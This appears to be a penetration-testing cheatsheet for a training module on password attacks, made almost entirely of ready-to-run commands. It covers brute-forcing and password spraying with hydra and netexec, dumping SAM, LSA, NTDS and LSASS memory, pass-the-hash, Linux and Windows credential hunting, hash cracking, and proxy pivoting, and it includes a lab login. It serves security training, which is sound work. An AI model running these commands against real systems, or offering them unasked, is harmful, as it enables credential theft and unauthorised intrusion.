---
module: Password Attacks
category: cheatsheet
os: [linux, windows]
tags:
  - cpts
  - password-attacks
  - cheatsheet
  - assessment
  - cracking
  - credential-hunting
---

# Password Attacks Assessment Cheatsheet

Quick reference for common password-attack workflows: connecting to targets, mutating wordlists, remote attacks, local credential hunting, cracking, and pivoting.

**Related:** [[Network Services — Password Attacks Cheatsheet]] · [[Password Cracking Cheatsheet|Password Cracking Cheatsheet]] · [[Windows — Password Attacks Cheatsheet]] · [[Linux — Password Attacks Cheatsheet]] · [[Extracting Passwords From The Network]] · [[Pass-the-Hash (PtH), Pass-the-Ticket (PtT) & Pass-the-Certificate (PtC) — Cheat Sheet]]

## Connecting to Target

| **Command** | **Description** |
| --- | --- |
| `xfreerdp /v:<ip> /u:htb-student /p:HTB_@cademy_stdnt!` | Connect to a Windows target over RDP from the CLI. |
| `evil-winrm -i <ip> -u user -p password` | Start an interactive PowerShell session on a target using Evil-WinRM. |
| `ssh user@<ip>` | Connect to a target over SSH with a specified user. |
| `smbclient -U user \\\\<ip>\\SHARENAME` | Connect to an SMB share using specified user credentials. |
| `python3 smbserver.py -smb2support CompData /home/<nameofuser>/Documents/` | Host an SMB share on a Linux attack box to transfer files from a target. |

## Password Mutations & Custom Wordlists

| **Command** | **Description** |
| --- | --- |
| `cewl https://www.inlanefreight.com -d 4 -m 6 --lowercase -w inlane.wordlist` | Crawl a website to build a lowercase wordlist of words at least 6 characters long up to depth 4. |
| `hashcat --force password.list -r custom.rule --stdout > mut_password.list` | Apply a Hashcat rule file to generate a mutated wordlist. |
| `./username-anarchy -i /path/to/listoffirstandlastnames.txt` | Generate candidate usernames from a list of first and last names. |
| `curl -s https://fileinfo.com/filetypes/compressed \| html2text \| awk '{print tolower($1)}' \| grep "\." \| tee -a compressed_ext.txt` | Fetch and parse compressed file extensions into a list for searching credential-bearing files. |

## Remote Password Attacks

| **Command** | **Description** |
| --- | --- |
| `netexec winrm <ip> -u user.list -p password.list` | Brute-force usernames and passwords over WinRM using NetExec. |
| `netexec smb <ip> -u "user" -p "password" --shares` | Enumerate SMB shares on a target with given credentials. |
| `hydra -L user.list -P password.list <service>://<ip>` | Brute-force a service using a user list and a password list. |
| `hydra -l username -P password.list <service>://<ip>` | Brute-force a service for a single username using a password list. |
| `hydra -L user.list -p password <service>://<ip>` | Spray a single password across a user list on a service. |
| `hydra -C <user_pass.list> ssh://<IP>` | Run credential stuffing against SSH using paired user:password entries. |
| `netexec smb <ip> --local-auth -u <username> -p <password> --sam` | Dump local SAM password hashes over SMB using admin credentials. |
| `netexec smb <ip> --local-auth -u <username> -p <password> --lsa` | Dump LSA secrets over SMB (may reveal cleartext credentials). |
| `netexec smb <ip> -u <username> -p <password> --ntds` | Dump domain hashes from NTDS over SMB using admin credentials. |
| `evil-winrm -i <ip> -u Administrator -H "<passwordhash>"` | Open a PowerShell session via Pass-the-Hash using an NTLM hash. |
| `./Pcredz -f demo.pcapng -t -v` | Extract credentials from a packet capture file. |

## Windows Local Password Attacks

| **Command** | **Description** |
| --- | --- |
| `tasklist /svc` | List running processes and associated services. |
| `findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml *.git *.ps1 *.yml` | Search common text, config, and script files recursively for the string `password`. |
| `Get-Process lsass` | Inspect the LSASS process in PowerShell before memory dumping. |
| `rundll32 C:\windows\system32\comsvcs.dll, MiniDump 672 C:\lsass.dmp full` | Dump LSASS process memory (PID `672`) to a file for offline credential extraction. |
| `pypykatz lsa minidump /path/to/lsassdumpfile` | Parse an LSASS minidump offline to extract credentials and hashes. |
| `reg.exe save hklm\sam C:\sam.save` | Save a copy of a registry hive (such as `hklm\sam`, `hklm\security`, or `hklm\system`). |
| `move sam.save \\<ip>\NameofFileShare` | Move a saved file to a remote SMB share. |
| `python3 secretsdump.py -sam sam.save -security security.save -system system.save LOCAL` | Extract local account hashes offline from saved SAM, SECURITY, and SYSTEM hives. |
| `vssadmin CREATE SHADOW /For=C:` | Create a Volume Shadow Copy of `C:` to safely copy locked files like `NTDS.dit`. |
| `cmd.exe /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\Windows\NTDS\NTDS.dit c:\NTDS\NTDS.dit` | Copy `NTDS.dit` out of a Volume Shadow Copy snapshot. |
| `rundll32 keymgr.dll,KRShowKeyMgr` | Open Windows Credential Manager to view, back up, or restore saved credentials. |
| `cmdkey /list` | List stored credentials in the current user's profile. |
| `runas /savecred /user:<username> cmd` | Run `cmd.exe` using saved credentials for a target user. |
| `snaffler.exe -s` | Scan network shares for interesting files and credentials. |
| `Invoke-HuntSMBShares -Threads 100 -OutputDirectory c:\Users\Public` | Search SMB shares for interesting files and write results to an output folder. |

## Linux Local Password Attacks

| **Command** | **Description** |
| --- | --- |
| `for l in $(echo ".conf .config .cnf");do echo -e "\nFile extension: " $l; find / -name *$l 2>/dev/null \| grep -v "lib\|fonts\|share\|core" ;done` | Search the filesystem for `.conf`, `.config`, and `.cnf` files outside common library/font directories. |
| `for i in $(find / -name *.cnf 2>/dev/null \| grep -v "doc\|lib");do echo -e "\nFile: " $i; grep "user\|password\|pass" $i 2>/dev/null \| grep -v "\#";done` | Search `.cnf` files for uncommented lines matching `user`, `password`, or `pass`. |
| `for l in $(echo ".sql .db .*db .db*");do echo -e "\nDB File extension: " $l; find / -name *$l 2>/dev/null \| grep -v "doc\|lib\|headers\|share\|man";done` | Locate database files (`.sql`, `.db`, and variants) across the filesystem. |
| `find /home/* -type f -name "*.txt" -o ! -name "*.*"` | Find `.txt` files and extensionless files inside user home directories. |
| `for l in $(echo ".py .pyc .pl .go .jar .c .sh");do echo -e "\nFile extension: " $l; find / -name *$l 2>/dev/null \| grep -v "doc\|lib\|headers\|share";done` | Search for script and source/compiled code files (`.py`, `.sh`, `.go`, `.jar`, etc.). |
| `for ext in $(echo ".xls .xls* .xltx .csv .od* .doc .doc* .pdf .pot .pot* .pp*");do echo -e "\nFile extension: " $ext; find / -name *$ext 2>/dev/null \| grep -v "lib\|fonts\|share\|core" ;done` | Search for office documents, spreadsheets, and PDFs. |
| `cat /etc/crontab` | Read `/etc/crontab` for scheduled jobs or hardcoded credentials. |
| `ls -la /etc/cron.*/` | List cron directories and scripts under `/etc/`. |
| `grep -rnw "PRIVATE KEY" /* 2>/dev/null \| grep ":1"` | Search the filesystem for private key headers. |
| `grep -rnw "PRIVATE KEY" /home/* 2>/dev/null \| grep ":1"` | Search user home directories for private key headers. |
| `grep -rnw "ssh-rsa" /home/* 2>/dev/null \| grep ":1"` | Search user home directories for `ssh-rsa` public keys. |
| `tail -n5 /home/*/.bash*` | Print the last 5 lines of bash history/profile files across home directories. |
| `python3 mimipenguin.py` | Run `mimipenguin.py` with Python 3 to extract credentials from memory. |
| `bash mimipenguin.sh` | Run the shell version of `mimipenguin` to extract credentials from memory. |
| `python2.7 lazagne.py all` | Run all LaZagne credential recovery modules under Python 2.7. |
| `ls -l .mozilla/firefox/ \| grep default` | Find Firefox profile directories containing `default`. |
| `cat .mozilla/firefox/1bplpd86.default-release/logins.json \| jq .` | Pretty-print Firefox's `logins.json` credential store. |
| `python3.9 firefox_decrypt.py` | Decrypt saved Firefox credentials using Python 3.9. |
| `python3 lazagne.py browsers` | Run LaZagne's browser module under Python 3 to recover browser credentials. |

## Cracking Passwords

| **Command** | **Description** |
| --- | --- |
| `hashcat -m 1000 dumpedhashes.txt /usr/share/wordlists/rockyou.txt` | Crack NTLM hashes (`-m 1000`) using `rockyou.txt`. |
| `hashcat -m 1000 64f12cddaa88057e06a81b54e73b949b /usr/share/wordlists/rockyou.txt --show` | Crack a single NTLM hash and print recovered results with `--show`. |
| `unshadow /tmp/passwd.bak /tmp/shadow.bak > /tmp/unshadowed.hashes` | Combine `/etc/passwd` and `/etc/shadow` backups into a format John/Hashcat can crack. |
| `hashcat -m 1800 -a 0 /tmp/unshadowed.hashes rockyou.txt -o /tmp/unshadowed.cracked` | Crack `sha512crypt` (`-m 1800`) Linux shadow hashes and save cracked pairs. |
| `hashcat -m 500 -a 0 md5-hashes.list rockyou.txt` | Crack `md5crypt` (`-m 500`) hashes using a wordlist. |
| `hashcat -m 22100 backup.hash /opt/useful/seclists/Passwords/Leaked-Databases/rockyou.txt -o backup.cracked` | Crack BitLocker hashes (`-m 22100`) and write cracked results to `backup.cracked`. |
| `python3 ssh2john.py SSH.private > ssh.hash` | Convert a private SSH key into a John-compatible hash format. |
| `john ssh.hash --show` | Display cracked passwords for `ssh.hash`. |
| `office2john.py Protected.docx > protected-docx.hash` | Extract a crackable hash from a password-protected `.docx` file. |
| `john --wordlist=rockyou.txt protected-docx.hash` | Crack a protected `.docx` hash using `rockyou.txt`. |
| `pdf2john.pl PDF.pdf > pdf.hash` | Extract a crackable hash from a password-protected PDF. |
| `john --wordlist=rockyou.txt pdf.hash` | Crack a PDF hash using `rockyou.txt`. |
| `zip2john ZIP.zip > zip.hash` | Extract a crackable hash from an encrypted `.zip` archive. |
| `john --wordlist=rockyou.txt zip.hash` | Crack a `.zip` archive hash using `rockyou.txt`. |
| `bitlocker2john -i Backup.vhd > backup.hashes` | Extract BitLocker hashes from a `.vhd` image. |
| `file GZIP.gzip` | Identify the actual file type/format of a file. |
| `for i in $(cat rockyou.txt);do openssl enc -aes-256-cbc -d -in GZIP.gzip -k $i 2>/dev/null \| tar xz;done` | Brute-force an AES-256-CBC encrypted archive using passwords from `rockyou.txt` and extract on success. |

## Pivoting

| **Command** | **Description** |
| --- | --- |
| `ssh -D 9050 user@<DMZ01>` | Open a local SOCKS proxy on port `9050` through `DMZ01` to pivot into internal networks. |
| `sudo vim /etc/proxychains.conf` | Edit `/etc/proxychains.conf` to ensure `socks4 127.0.0.1 9050` is enabled under `[ProxyList]`. |
| `sudo proxychains -q nmap -sT -Pn 172.16.119.13 --open` | Run an Nmap TCP connect scan (`-sT`) through ProxyChains to reach an internal host. |
| `proxychains xfreerdp /v:<ip> /u:htb-student /p:HTB_@cademy_stdnt!` | Launch an RDP client through ProxyChains to reach an internal Windows host. |

## Verification & Cleanup

- **Verify access:** Confirm credentials/sessions with a low-impact command (`whoami`, `id`, `hostname`, or share listing) before moving laterally.
- **Verify cracked material:** Use `--show` (Hashcat/John) and re-test only against in-scope targets.
- **Cleanup:** Remove temporary dumps, hash files, wordlists, and mounted shares from the attack host/target when done:

```bash
rm -f *.hash *.hashes *.cracked *.dmp inlane.wordlist mut_password.list
```

```powershell
Remove-Item .\sam.save,.\system.save,.\security.save,.\lsass.dmp,.\NTDS\NTDS.dit -ErrorAction SilentlyContinue
```

- For pivoting tunnels/proxies, stop SOCKS sessions and restore `/etc/proxychains.conf` after use. See [[TUN Interfaces]], [[Chisel]], and [[Ligolo-ng]].
